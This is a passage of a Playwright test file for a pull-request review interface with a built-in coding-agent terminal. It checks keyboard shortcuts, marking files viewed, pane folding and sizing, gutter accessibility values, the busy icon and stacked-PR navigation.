  await fresh.locator('#pr-head .tab', { hasText: 'Detail' }).click();
  await fresh.locator('#diff-body').click();
  await fresh.keyboard.press('Alt+KeyJ');
  await fresh.keyboard.press('Alt+KeyK');
  await fresh.waitForFunction(() => document.getElementById('diff-path').textContent === 'long.txt');
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  assert.equal(await isOpen(), true, 'the Files tab draws it open');
  assert.equal(await fresh.locator('.file.sel').isVisible(), true);
  await fresh.close();
});

// Alt+X is the loop: tick, and on to the next unviewed file, round to the top
// past the end, until none is left -- which it says, staying put. With no
// file open it opens the first unviewed file and ticks nothing.
test('Alt+X ticks the open file and opens the next unviewed, round the top, until none is left', { skip }, async () => {
  const { fresh, typed } = await agentPage({ st: withLong(status) });
  await fresh.keyboard.press('Alt+KeyX');
  await fresh.waitForFunction(() => document.getElementById('diff-path').textContent === 'long.txt');
  assert.equal(await filesTab(fresh), 'Files (0/3)', 'opening the first ticks nothing');
  await openFile(fresh, 'evil.js');
  await fresh.locator('#term-host').click();
  for (const [next, count] of [['app.tsx', 1], ['long.txt', 2]]) {
    await fresh.keyboard.press('Alt+KeyX');
    await fresh.waitForFunction((next) => document.getElementById('diff-path').textContent === next, next);
    assert.equal(await filesTab(fresh), `Files (${count}/3)`);
  }
  await fresh.keyboard.press('Alt+KeyX');
  await fresh.waitForSelector('#toast:not([hidden])');
  assert.match(await fresh.textContent('#toast'), /Every file is viewed/);
  assert.equal(await filesTab(fresh), 'Files (3/3)');
  assert.equal(await openPath(fresh), 'long.txt', 'and stays on the last one');
  assert.equal(typed().length, 0);
  // A tick GitHub refused: said, and not moved on from.
  await fresh.locator('#diff-viewed').uncheck();
  await fresh.waitForFunction(() => document.querySelectorAll('.file.viewed').length === 2);
  await fresh.route('**/api/pr/viewed', (r) => r.fulfill({ status: 500, json: { error: 'gh: no' } }));
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyX');
  await fresh.waitForFunction(() => /Not marked viewed: gh: no/.test(document.getElementById('toast').textContent));
  assert.equal(await openPath(fresh), 'long.txt');
  assert.equal(await filesTab(fresh), 'Files (2/3)');
  await fresh.close();
});

// A click on the box that GitHub has not answered yet leaves `viewed` as it
// was. Alt+X waits for it: an untick in flight is ticked again once it lands,
// rather than skipped as already viewed, and a tick in flight is not sent a
// second time.
test('Alt+X waits for a tick or untick still in flight on the open file', { skip }, async () => {
  const { fresh } = await agentPage({ st: withLong(status) });
  const puts = [];
  let answer = () => {};
  await fresh.route('**/api/pr/viewed', async (r) => {
    puts.push(r.request().postDataJSON());
    if (puts.length === 2 || puts.length === 4) await new Promise((res) => { answer = res; });
    await r.fulfill({ json: { ok: true } });
  });
  await openFile(fresh, 'long.txt');
  await fresh.locator('#diff-viewed').check();
  await fresh.waitForFunction(() => document.querySelectorAll('.file.viewed').length === 1);
  await fresh.locator('#diff-viewed').uncheck();   // the second PUT: held
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyX');
  await settle(fresh);
  assert.equal(await openPath(fresh), 'long.txt', 'nothing moves while the untick is unanswered');
  answer();
  await fresh.waitForFunction(() => document.getElementById('diff-path').textContent === 'evil.js');
  assert.deepEqual(puts.map((p) => p.viewed), [true, false, true], 'the untick lands, then Alt+X ticks again');
  assert.equal(await filesTab(fresh), 'Files (1/3)');
  // And a tick in flight is waited for, not sent again.
  await fresh.locator('#diff-viewed').check();   // the fourth PUT: held
  await fresh.keyboard.press('Alt+KeyX');
  await settle(fresh);
  assert.equal(await openPath(fresh), 'evil.js', 'nothing moves while the tick is unanswered');
  answer();
  await fresh.waitForFunction(() => document.getElementById('diff-path').textContent === 'app.tsx');
  assert.deepEqual(puts.map((p) => p.viewed), [true, false, true, true]);
  await fresh.close();
});

// Alt+G goes to the coding agent and never hides it: the first press puts the
// focus in its terminal, and one made there folds the diff for the room, or
// brings it back. The page's clock is held, and moved by hand, because a second
// press within AGAIN_MS does something else (the next test) and how long a
// press takes depends on the machine.
const foldedPanes = (p) => p.$eval('main', (m) => ['diff', 'term', 'queue'].filter((x) => m.classList.contains(`${x}-off`)));
const focusIn = (p, sel) => p.evaluate((s) => document.querySelector(s).contains(document.activeElement), sel);
const passTime = (p, ms) => p.evaluate((ms) => {
  window.clock = (window.clock ?? performance.now()) + ms;
  performance.now = () => window.clock;   // an own property, over Performance.prototype's
}, ms);
test('Alt+G goes to the coding agent, and pressed there folds the diff and brings it back', { skip }, async () => {
  const { fresh, typed } = await agentPage();
  const press = async () => { await passTime(fresh, 1000); await fresh.keyboard.press('Alt+KeyG'); };
  await fresh.locator('#term-host').click();
  await press();
  assert.deepEqual(await foldedPanes(fresh), [], 'with no file open there is nothing to fold');
  await openFile(fresh);
  assert.equal(await focusIn(fresh, '#term-host'), false);
  await press();
  assert.equal(await focusIn(fresh, '#term-host'), true, 'from elsewhere it goes to the terminal');
  assert.deepEqual(await foldedPanes(fresh), [], 'and folds nothing');
  await press();
  assert.deepEqual(await foldedPanes(fresh), ['diff'], 'from the terminal it folds the diff');
  assert.equal(await focusIn(fresh, '#term-host'), true);
  await press();
  assert.deepEqual(await foldedPanes(fresh), [], 'and brings it back');
  assert.equal(await focusIn(fresh, '#term-host'), true);
  await fresh.click('#term-fold');
  assert.deepEqual(await foldedPanes(fresh), ['term']);
  await press();
  assert.deepEqual(await foldedPanes(fresh), [], 'a folded terminal opens');
  assert.equal(await focusIn(fresh, '#term-host'), true, 'with the focus in it');
  await settle(fresh);
  assert.deepEqual(typed(), [], 'the agent got none of it');
  await fresh.close();
});

// Two presses in quick succession end with the agent enlarged wherever they
// started, as a queue tab's key pressed twice enlarges the queue. From the
// terminal, or with the diff folded already, plain alternation would end with
// the diff open.
test('Alt+G pressed twice gives the coding agent the room, wherever it starts', { skip }, async () => {
  const { fresh } = await agentPage();
  const twice = async () => {
    await passTime(fresh, 1000);
    await fresh.keyboard.press('Alt+KeyG');
    await fresh.keyboard.press('Alt+KeyG');
  };
  const enlarged = async (from) => {
    assert.deepEqual(await foldedPanes(fresh), ['diff'], from);
    assert.equal(await focusIn(fresh, '#term-host'), true, from);
  };
  await openFile(fresh);
  await twice();
  await enlarged('from outside the terminal');
  await openFile(fresh);
  await fresh.locator('#term-host').click();
  await twice();
  await enlarged('from the terminal');
  await fresh.locator('#diff-fold').focus();
  await twice();
  await enlarged('from outside it, with the diff folded already');
  await fresh.close();
});

// Alt+= is Alt+G for the diff: to it, then the coding agent folded for the room.
// The focus lands on the body that scrolls, so the arrows read on from there.
// With no file open there is no diff to go to, and the agent gets the key.
test('Alt+= goes to the diff, and pressed there folds the coding agent and brings it back', { skip }, async () => {
  const { fresh, typed } = await agentPage();
  const press = async () => { await passTime(fresh, 1000); await fresh.keyboard.press('Alt+Equal'); };
  const twice = async () => { await press(); await fresh.keyboard.press('Alt+Equal'); };
  const inDiff = () => fresh.evaluate(() => document.activeElement.id === 'diff-body');
  await fresh.locator('#term-host').click();
  await press();
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(typed(), [{ type: 'input', data: '\x1b=' }], 'with no file open the agent gets it');
  await fresh.route('**/api/diff', (r) => r.fulfill({ json: { path: 'evil.js',
    patch: '@@ -0,0 +1,200 @@\n' + Array.from({ length: 200 }, (_, i) => `+line ${i}`).join('\n') } }));
  await openFile(fresh);
  await fresh.locator('#term-host').click();
  await press();
  assert.equal(await inDiff(), true, 'from the terminal it goes to the diff');
  assert.deepEqual(await foldedPanes(fresh), [], 'and folds nothing');
  await fresh.keyboard.press('ArrowDown');
  await fresh.waitForFunction(() => document.getElementById('diff-body').scrollTop > 0);
  await press();
  assert.deepEqual(await foldedPanes(fresh), ['term'], 'from the diff it folds the coding agent');
  assert.equal(await inDiff(), true);
  await press();
  assert.deepEqual(await foldedPanes(fresh), [], 'and brings it back');
  assert.equal(await inDiff(), true, 'without taking the focus to it');
  await fresh.click('#diff-fold');
  await fresh.locator('#term-host').click();
  await press();
  assert.deepEqual(await foldedPanes(fresh), [], 'a folded diff opens');
  assert.equal(await inDiff(), true, 'with the focus in it');
  await fresh.locator('#term-host').click();
  await twice();
  assert.deepEqual(await foldedPanes(fresh), ['term'], 'twice from outside, the diff has the room');
  await fresh.locator('#term-fold').focus();
  await twice();
  assert.deepEqual(await foldedPanes(fresh), ['term'], 'and with the coding agent folded already');
  await passTime(fresh, 1000);
  await fresh.keyboard.press('Alt+KeyG');
  assert.deepEqual(await foldedPanes(fresh), [], 'Alt+G then opens the coding agent');
  assert.equal(await focusIn(fresh, '#term-host'), true);
  await settle(fresh);
  assert.equal(typed().length, 1, 'the agent got nothing more');
  await fresh.close();
});

// A file that leaves the pull request while it is being read after Alt+= takes
// the diff with it, and the focus would fall to <body>, with the coding agent
// still folded for a diff that is gone. It goes back to the agent instead.
test('a diff closed by a poll while Alt+= has the focus in it hands the focus to the coding agent', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  await openFile(fresh);
  await passTime(fresh, 1000);
  await fresh.keyboard.press('Alt+Equal');
  await fresh.keyboard.press('Alt+Equal');
  assert.deepEqual(await foldedPanes(fresh), ['term']);
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'diff-body');
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, files: pr.files.filter((f) => f.path !== 'evil.js') } } }));
  const polled = fresh.waitForResponse('**/api/status');
  await fresh.clock.fastForward(61_000);
  await polled;
  await fresh.waitForFunction(() => document.getElementById('diff').hidden);
  assert.deepEqual(await foldedPanes(fresh), [], 'the coding agent back');
  assert.equal(await focusIn(fresh, '#term-host'), true, 'with the focus in it');
  await fresh.close();
});

// Alt+W from the terminal, by the same rule: Wrap is pressed while there is a
// Wrap to press, and with no file open the agent gets the key.
test('Alt+W presses Wrap from the terminal while a file is open', { skip }, async () => {
  const { fresh, typed } = await agentPage();
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyW');
  for (let i = 0; !typed().length && i < 100; i++) await fresh.waitForTimeout(50);
  assert.deepEqual(typed(), [{ type: 'input', data: '\x1bw' }]);
  await openFile(fresh);
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyW');
  await fresh.waitForFunction(() => document.getElementById('diff-wrap').getAttribute('aria-pressed') === 'true');
  await settle(fresh);
  assert.equal(typed().length, 1);
  await fresh.keyboard.press('Alt+KeyW');   // and back, so the stored choice does not leak into later pages
  await fresh.waitForFunction(() => document.getElementById('diff-wrap').getAttribute('aria-pressed') === 'false');
  await fresh.close();
});

// Right after the name, not across the header beside *viewed*: the path is as
// wide as its text, and the auto margin is on what comes after the @. Only
// there -- a second one on Wrap left *viewed* to History mid-header. The copy
// button comes first, against the name it copies, and the @ after it.
test('copy and @ sit against the end of the filename, and the rest stays packed at the right', { skip }, async () => {
  const fresh = await newPage();
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  const gap = (a, b) => fresh.evaluate(([a, b]) => document.querySelector(b).getBoundingClientRect().left
    - document.querySelector(a).getBoundingClientRect().right, [a, b]);
  const copy = await gap('#diff-path bdi', '#diff-copy');
  assert.ok(copy >= 0 && copy < 12, `copy is ${copy}px from the filename`);
  const at = await gap('#diff-copy', '#diff-mention');
  assert.ok(at >= 0 && at < 12, `@ is ${at}px from copy`);
  const before = await fresh.evaluate(() => document.getElementById('diff-wrap').getBoundingClientRect().left
    - document.getElementById('diff-out').getBoundingClientRect().right);
  assert.ok(before < 12, `Wrap is ${before}px after History`);
  await fresh.close();
});

// A deleted file leaves nothing in the working tree for a mention to attach,
// so its @ hides once the patch says so -- and the next file brings it back.
test('a deleted file has no @, and the next file has it back', { skip }, async () => {
  const fresh = await newPage();
  await fresh.route('**/api/diff', (r) => {
    const { path } = r.request().postDataJSON();
    return r.fulfill({ json: { path, patch: path === 'evil.js' ? '@@ -1,1 +0,0 @@\n-gone' : '@@ -0,0 +1,1 @@\n+here' } });
  });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff h1.del');
  assert.equal(await fresh.locator('#diff-mention').isHidden(), true);
  await fresh.locator('.file[data-path="app.tsx"] .path').click();
  await fresh.waitForSelector('#diff h1.add');
  assert.equal(await fresh.locator('#diff-mention').isVisible(), true);
  await fresh.close();
});

// A deleted binary has no patch for the title to read DELETED from, so only
// GitHub's `deleted` says so -- and until /api/diff answers nothing does, so
// the @ waits for it rather than naming a file that may be gone.
test('a deleted file with no patch has no @, nor one while it loads', { skip }, async () => {
  const fresh = await newPage();
  let answer;
  await fresh.route('**/api/diff', (r) => { answer = () => r.fulfill({ json: { path: 'evil.js', patch: null, deleted: true } }); });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .empty');
  for (let i = 0; !answer && i < 100; i++) await fresh.waitForTimeout(50);
  assert.equal(await fresh.locator('#diff-mention').isHidden(), true);
  answer();
  await fresh.waitForFunction(() => document.querySelector('#diff-body .empty')?.textContent.includes('No diff'));
  assert.equal(await fresh.locator('#diff-mention').isHidden(), true);
  await fresh.close();
});

test('@ with the agent disconnected types nothing and says so', { skip }, async () => {
  const fresh = await newPage({ pty: (ws) => ws.close() });
  await fresh.waitForFunction(() => document.getElementById('term-host').textContent.includes('coding agent exited'));
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  await fresh.locator('#diff-mention').click();
  await fresh.waitForFunction(() => document.getElementById('toast').textContent.includes('not connected'));
  // Not moved to a terminal nothing reads, where Alt+W is off.
  assert.equal(await fresh.evaluate(() => document.activeElement.closest('#term-host') == null), true);
  await fresh.close();
});

// The queue's ceiling used to be 40% of the window, which a listing outgrew.
// It is now whatever leaves the terminal its floor, with a diff open or not.
test('the queue drags up until the terminal is at its 120px floor, with or without a diff', { skip }, async () => {
  const fresh = await newPage();
  await fresh.setViewportSize({ width: 1280, height: 1000 });
  await fresh.evaluate(() => document.querySelector('main').style.setProperty('--h-queue', '2000px'));
  const height = (sel) => fresh.$eval(sel, (el) => Math.round(el.getBoundingClientRect().height));
  assert.equal(await height('#term'), 120);
  assert.ok(await height('#queue') > 800, `the queue is ${await height('#queue')}px of 1000`);
  // The notices list, as full as it gets, comes out of the queue too: the
  // limit was measured without it, and a queue at that limit left the
  // terminal 120px less the list -- shorter than its own header.
  const queueAlone = await height('#queue');
  await fresh.evaluate(async () => {
    const { notice } = await import('/ui.js');
    for (const n of [1, 2, 3, 4, 5, 6]) notice(`notice ${n}`);
  });
  const frame = () => fresh.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
  await frame();   // the ResizeObserver that sets --notices-h runs before a paint, not at once
  const list = await height('#notices');
  assert.ok(list > 80, `the list is ${list}px, at its cap`);
  assert.equal(await height('#term'), 120, 'the list\'s height comes out of the queue, not the terminal');
  const shrunk = queueAlone - await height('#queue');
  assert.ok(Math.abs(shrunk - list) <= 1, `the queue gave up ${shrunk}px for a ${list}px list (each rounded)`);
  await openFile(fresh);
  assert.equal(await height('#term'), 120, 'the diff\'s share comes out of the queue, not the terminal');
  assert.ok(await height('#diff') >= 140);
  await fresh.locator('#diff-fold').click();   // folded to its bar: the third --queue-max
  await frame();
  // >=, not ==: this --queue-max rounds the bar up to 40px, so the terminal
  // keeps a pixel or two over its floor here.
  const folded = await height('#term');
  assert.ok(folded >= 120 && folded < 125, `the terminal is ${folded}px with the diff folded`);
  await fresh.evaluate(() => document.getElementById('notices').replaceChildren());
  await frame();
  assert.equal(await height('#notices'), 0, 'an empty list takes no room');
  assert.equal(await height('#term'), folded, 'and its room goes back to the queue, not the terminal');
  await fresh.close();
});

// The diff's cap was half of <main> with the list inside it, so in a short
// window a diff at its cap and a full list left the queue at its floor and the
// terminal paid the rest: 80px of a 600px <main>. Half of <main> less the list
// keeps the floor to the same window height it held to before there was a list.
test('a diff at its cap and a full notices list still leave the terminal its 120px in a short window', { skip }, async () => {
  const fresh = await newPage();
  await fresh.setViewportSize({ width: 1280, height: 600 });
  await openFile(fresh);
  await fresh.evaluate(async () => {
    document.querySelector('main').style.setProperty('--h-diff', '2000px');
    const { notice } = await import('/ui.js');
    for (const n of [1, 2, 3, 4, 5, 6]) notice(`notice ${n}`);
  });
  await fresh.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
  const height = (sel) => fresh.$eval(sel, (el) => el.getBoundingClientRect().height);
  assert.ok(await height('#notices') > 80, 'the list is at its cap');
  const term = await height('#term');
  assert.ok(term >= 119.5, `the terminal is ${term}px`);
  await fresh.close();
});

// The diff's gutter is placed by its distance under the list, but its
// aria-valuenow divided that by all of <main>, list included: 50 for a line
// halfway down the room the diff can have, and a number that moved with the list.
test('the diff gutter says its place in the room under the notices list', { skip }, async () => {
  const fresh = await newPage();
  await openFile(fresh);
  await fresh.evaluate(async () => {
    document.querySelector('main').style.setProperty('--h-diff', '300px');
    const { notice } = await import('/ui.js');
    for (const n of [1, 2, 3, 4]) notice(`notice ${n}`);
  });
  await fresh.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
  const want = await fresh.evaluate(() => {
    const r = document.querySelector('main').getBoundingClientRect();
    const list = document.getElementById('notices').getBoundingClientRect().height;
    const g = document.getElementById('gut-diff').getBoundingClientRect();
    return String(Math.round(((g.top - r.top - list) / (r.height - list)) * 100));
  });
  assert.equal(await fresh.getAttribute('#gut-diff', 'aria-valuenow'), want);
  await fresh.close();
});

// A gutter's aria-valuenow is said again when the notices list changes, which
// touches nothing on <main> that the other observers watch. A queue at its
// limit is the case where the number moves: the list comes out of the queue.
test('a notice that moves the queue\'s gutter has it say its new place', { skip }, async () => {
  const fresh = await newPage();
  await fresh.evaluate(() => document.querySelector('main').style.setProperty('--h-queue', '2000px'));
  const said = () => fresh.getAttribute('#gut-queue', 'aria-valuenow');
  const now = () => fresh.$eval('#gut-queue', (g) => {
    const r = document.querySelector('main').getBoundingClientRect();
    return String(Math.round(((r.bottom - g.getBoundingClientRect().bottom) / r.height) * 100));
  });
  const before = await said();
  await fresh.evaluate(async () => {
    const { notice } = await import('/ui.js');
    for (const n of [1, 2, 3, 4, 5, 6]) notice(`notice ${n}`);
  });
  await fresh.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
  assert.notEqual(await now(), before, 'the list moved the gutter');
  assert.equal(await said(), await now());
  await fresh.close();
});

// The line between two panes is a pixel of one grey between two of another,
// so it says where it is: a grip at rest on the two across the right-hand
// column, and its own colour under the pointer.
test('a row gutter carries a grip, and its line lights up under the pointer', { skip }, async () => {
  const fresh = await newPage();
  const style = (pseudo) => fresh.$eval('#gut-queue', (g, p) => {
    const s = getComputedStyle(g, p);
    return { image: s.backgroundImage, color: s.backgroundColor, width: s.width };
  }, pseudo);
  assert.equal((await style('::before')).width, '36px');
  assert.notEqual((await style('::before')).color, 'rgba(0, 0, 0, 0)');
  assert.equal((await fresh.$eval('#gut-pr', (g) => getComputedStyle(g, '::before').content)), 'none', 'the pull request pane\'s edge has no grip');
  assert.equal((await style('::after')).image, 'none');
  await fresh.locator('#gut-queue').hover();
  assert.match((await style('::after')).image, /gradient/);
  // And it stays lit through a drag that runs past the gutter's clamp, where
  // the pointer is no longer over it. Under pointer capture :hover alone
  // passes this too, in both engines (2026-11-23), so it guards the behaviour,
  // not the .dragging class that style.css puts it on.
  const box = await fresh.locator('#gut-queue').boundingBox();
  await fresh.mouse.down();
  await fresh.mouse.move(box.x + box.width / 2, 2, { steps: 4 });
  assert.match((await style('::after')).image, /gradient/, 'lit while dragged past the clamp');
  await fresh.mouse.up();
  await fresh.mouse.move(box.x + box.width / 2, box.y - 300);
  assert.equal((await style('::after')).image, 'none', 'dark again once released');
  await fresh.close();
});

// A separator moves on one axis, and says which with aria-orientation. Up and
// Down used to resize the vertical ones too.
test('a separator moves only on the arrows along its own axis', { skip }, async () => {
  const fresh = await newPage();
  const size = () => fresh.$eval('main', (m) => m.style.getPropertyValue('--w-pr'));
  await fresh.locator('#gut-pr').focus();
  await fresh.keyboard.press('ArrowDown');
  assert.equal(await size(), '', 'Down leaves a vertical separator where it was');
  await fresh.keyboard.press('ArrowRight');
  assert.notEqual(await size(), '', 'Right moves it');
  await fresh.close();
});

// A folded pane still says when Claude is working, from the same bracketed turn
// as the tab icon -- so it appears on Enter and goes after 5s of quiet, and the
// mocked /pty here sends nothing to hold the turn open. Only folded: open, the
// terminal shows the turn itself. The 5s are Playwright's clock's, so the test
// does not spend them.
test('a folded terminal says it is working while a turn runs, and not after', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  const busy = () => fresh.locator('#term-busy').isVisible();
  await fresh.click('#term-host');
  await fresh.keyboard.press('Enter');
  assert.equal(await busy(), false, 'not shown while the pane is open');
  await fresh.click('#term-fold');
  assert.equal(await busy(), true, 'shown once folded mid-turn');
  assert.equal(await fresh.locator('#term-busy').textContent(), 'working');
  // Folding must not make the header a different height from the open one.
  assert.equal(await fresh.$eval('#term', (el) => el.getBoundingClientRect().height),
    await fresh.$eval('#term > header', (el) => el.getBoundingClientRect().height));
  await fresh.clock.fastForward(5_000);
  // Short, as in the repaint test: past the fast-forward, longer is a miss.
  await fresh.waitForFunction(() => document.getElementById('term-busy').hidden, null, { timeout: 10_000 });
  assert.equal(await busy(), false, 'gone when the turn ends');
  await fresh.close();
});

// The busy icon is written out in index.html (`data-busy`) and its red again in
// style.css (`--busy`), for the folded header's octagon. Nothing else would
// notice the attribute going missing -- the icon would turn into a fetch of
// /undefined while #term-busy above stayed right -- or the two reds parting.
// On Playwright's clock, like the test above, for the 5s of quiet.
test('a turn swaps the tab icon for the busy one, in the folded header\'s red', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  const icon = () => fresh.evaluate(() => {
    const link = document.querySelector('link[rel=icon]');
    return { href: link.getAttribute('href'), busy: link.dataset.busy };
  });
  const idle = await icon();
  assert.match(idle.busy ?? '', /^data:image\/svg\+xml,/, 'data-busy is on the icon link');
  assert.notEqual(idle.href, idle.busy);
  await fresh.click('#term-host');
  await fresh.keyboard.press('Enter');
  assert.equal((await icon()).href, idle.busy, 'busy while the turn runs');
  const logo = () => fresh.getAttribute('#logo', 'src');
  assert.equal(await logo(), idle.busy, 'and so is the tile in the corner');
  const fill = decodeURIComponent(idle.busy).match(/fill='(#\w{6})'/)?.[1];
  const token = await fresh.evaluate(() =>
    getComputedStyle(document.documentElement).getPropertyValue('--busy').trim());
  assert.equal(fill?.toLowerCase(), token.toLowerCase(), 'data-busy and --busy are one red');
  await fresh.clock.fastForward(5_000);
  await fresh.waitForFunction((busy) => document.querySelector('link[rel=icon]').getAttribute('href') !== busy,
    idle.busy, { timeout: 10_000 });
  assert.equal((await icon()).href, idle.href, 'idle again once the turn ends');
  assert.equal(await logo(), idle.href, 'the tile too');
  await fresh.close();
});

// A viewed tick changes every place that shows it: the row, its group's pie,
// the Files tab's count, and the diff pane's own box when that file is open --
// not the one box that was clicked, with the rest a poll behind.
test('marking a file viewed moves the tab count and the open diff\'s box with it', { skip }, async () => {
  const fresh = await newPage();
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  await fresh.locator('.file[data-path="evil.js"] input[type=checkbox]').check();
  await fresh.waitForFunction(() => [...document.querySelectorAll('#pr-head .tab')]
    .some((t) => t.textContent === 'Files (1/2)'));
  assert.equal(await fresh.locator('#diff-viewed').isChecked(), true);
  assert.equal(await fresh.locator('.file.viewed').count(), 1);
  // And the other way: the diff pane's box moves the row.
  await fresh.locator('#diff-viewed').uncheck();
  await fresh.waitForFunction(() => document.querySelectorAll('.file.viewed').length === 0);
  assert.ok((await fresh.locator('#pr-head .tab').allTextContents()).includes('Files (0/2)'));
  await fresh.close();
});

// A push while a file is open re-opens it, so it shows the pushed version. The
// path through paint() that does it runs only when the head moves, which no
// other test here makes happen -- and it once called a helper a local variable
// had shadowed, which would have thrown on every such poll.
test('a poll that moves the head re-opens the open file without an error, and keeps its fold', { skip }, async () => {
  const fresh = await newPage();
  const errors = [];
  fresh.on('pageerror', (e) => errors.push(e.message));
  let diffs = 0;
  await fresh.route('**/api/diff', (r) => {
    diffs++;
    return r.fulfill({ json: { path: 'evil.js', patch: '@@ -0,0 +1 @@\n+x' } });
  });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  await fresh.route('**/api/status', (r) => r.fulfill({ json: {
    ...status, pr: { ...pr, headRefOid: 'c'.repeat(40) },
  } }));
  // Folded first: the refresh goes through openDiff, not the row click's
  // openFile, so a push from the agent does not undo a fold made to talk to it.
  await fresh.click('#diff > header h1');
  await fresh.click('#pr-refresh');
  await fresh.waitForFunction(() => document.getElementById('diff-path').textContent === 'evil.js');
  await fresh.waitForTimeout(300);
  assert.deepEqual(errors, []);
  assert.equal(diffs, 2, 'the open file was fetched again');
  assert.equal(await fresh.locator('#diff-main').isVisible(), false, 'and the fold held');
  await fresh.close();
});

// A status read before a save lands carries the list as it was before the
// change -- the server answers them in order -- and painting it took the change
// back off the screen until the save's own answer put it back.
test('a poll that lands while a save is in flight does not undo it on screen', { skip }, async () => {
  const fresh = await newPage();
  const before = [{ text: 'tick me', done: false, issue: null, deleted: false }];
  let release;
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, queue: before } }));
  await fresh.route('**/api/queue', async (r) => {
    if (r.request().method() !== 'PUT') return r.fulfill({ json: before });
    await new Promise((res) => { release = res; });
    return r.fulfill({ json: r.request().postDataJSON().items });
  });
  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  await fresh.waitForSelector('#queue-body .item');
  const box = fresh.locator('#queue-body .item input[type=checkbox]');
  await box.check();
  await fresh.click('#pr-refresh');
  await fresh.waitForTimeout(300);
  assert.equal(await box.isChecked(), true, 'the poll did not untick it');
  release();
  await fresh.waitForFunction(() => document.querySelector('#queue-body .tab')?.textContent === 'Local (0)');
  await fresh.close();
});

// Most polls find nothing new. Rebuilding the panes anyway cost every row and
// listener, and put scroll, focus and folds back by hand every minute.
test('a poll that brings nothing new leaves the panes as they were', { skip }, async () => {
  const fresh = await newPage();
  await fresh.evaluate(() => {
    document.querySelector('#pr-body > *').dataset.mark = 'kept';
    document.querySelector('#queue-body > *').dataset.mark = 'kept';
  });
  await fresh.click('#pr-refresh');
  await fresh.waitForTimeout(300);
  assert.equal(await fresh.locator('#pr-body > [data-mark=kept]').count(), 1, 'PR pane not rebuilt');
  assert.equal(await fresh.locator('#queue-body > [data-mark=kept]').count(), 1, 'queue not rebuilt');
  await fresh.close();
});

// The switcher's stack mark, as the classes of its bars from the bottom up.
const stackBars = (page) => page.locator('#pr-switch .stack-mark i').evaluateAll((bars) => bars.map((b) => b.className));

// The fixture PR, one built on its branch, and one built on that. The switcher
// and the Stack tab both have to show the chain as a chain, and a row's #N has
// to be a link out while its Switch is the checkout -- one control each.
const STACK = [
  { number: 12, title: pr.title, headRefName: 'topic', baseRefName: 'main', isDraft: false, url: pr.url },
  { number: 13, title: 'Built on the fixture', headRefName: 'topic-2', baseRefName: 'topic', isDraft: true, url: `${REPO}/pull/13` },
  { number: 14, title: 'Built on that', headRefName: 'topic-3', baseRefName: 'topic-2', isDraft: false, url: `${REPO}/pull/14` },
];

test('stacked PRs nest in the switcher and the Stack tab, each linked and switchable', { skip }, async () => {
  const fresh = await newPage({ prs: STACK });
  const switched = [];
  await fresh.route('**/api/pr/switch', (r) => {
    switched.push(r.request().postDataJSON().url);
    return r.fulfill({ json: status });
  });
  await fresh.waitForSelector('#pr-switch[data-listed]');
  assert.deepEqual(await switcherLabels(fresh), [
    '#12 A fixture pull request',
    '  └ #13 (draft) Built on the fixture',
    '    └ #14 Built on that',
  ]);
  // The button says the one on screen, as its row does.
  assert.equal(await fresh.locator('#pr-switch .picker-value').textContent(), '#12 A fixture pull request');
  // And where it sits in its stack, as a mark in front: on the ground, with
  // two levels built on it. A shape, so the button's name says it in words.
  assert.deepEqual(await stackBars(fresh), ['ground', 'here', 'over', 'over']);
  assert.equal(await fresh.locator('#pr-switch').getAttribute('aria-label'),
    'pull request: #12 A fixture pull request, ↑2 built on, from main');
  assert.equal(await fresh.locator('#pr-switch .stack-mark').getAttribute('title'), 'Stack: ↑2 built on, from main');
  // It sits inside the button's line of text: the header is no taller for it.
  const box = (sel) => fresh.locator(sel).evaluate((el) => el.getBoundingClientRect().height);
  assert.ok(await box('#pr-switch .stack-mark') <= await box('#pr-switch .picker-value'), 'the mark is taller than the text');

  const tab = fresh.locator('#pr-head .tab', { hasText: 'Stack' });
  assert.equal(await tab.textContent(), 'Stack (↑2)');
  await tab.click();
  // The tab is read on its own, so it names the PR as well as the branch, and
  // the branch in the code face.
  assert.equal(await fresh.locator('#pr-body .pr-into-label').textContent(), 'Pull requests built on PR #12 (branch topic)');
  assert.equal(await fresh.locator('#pr-body .pr-into-label code.branch').textContent(), 'topic');
  assert.deepEqual(await fresh.locator('#pr-body .pr-into > ul > li > .pr-row .pr-num').allTextContents(), ['#13']);
  assert.deepEqual(await fresh.locator('#pr-body .pr-into ul ul .pr-num').allTextContents(), ['#14']);
  const link = fresh.locator('#pr-body .pr-num', { hasText: '#14' });
  assert.equal(await link.getAttribute('href'), `${REPO}/pull/14`);
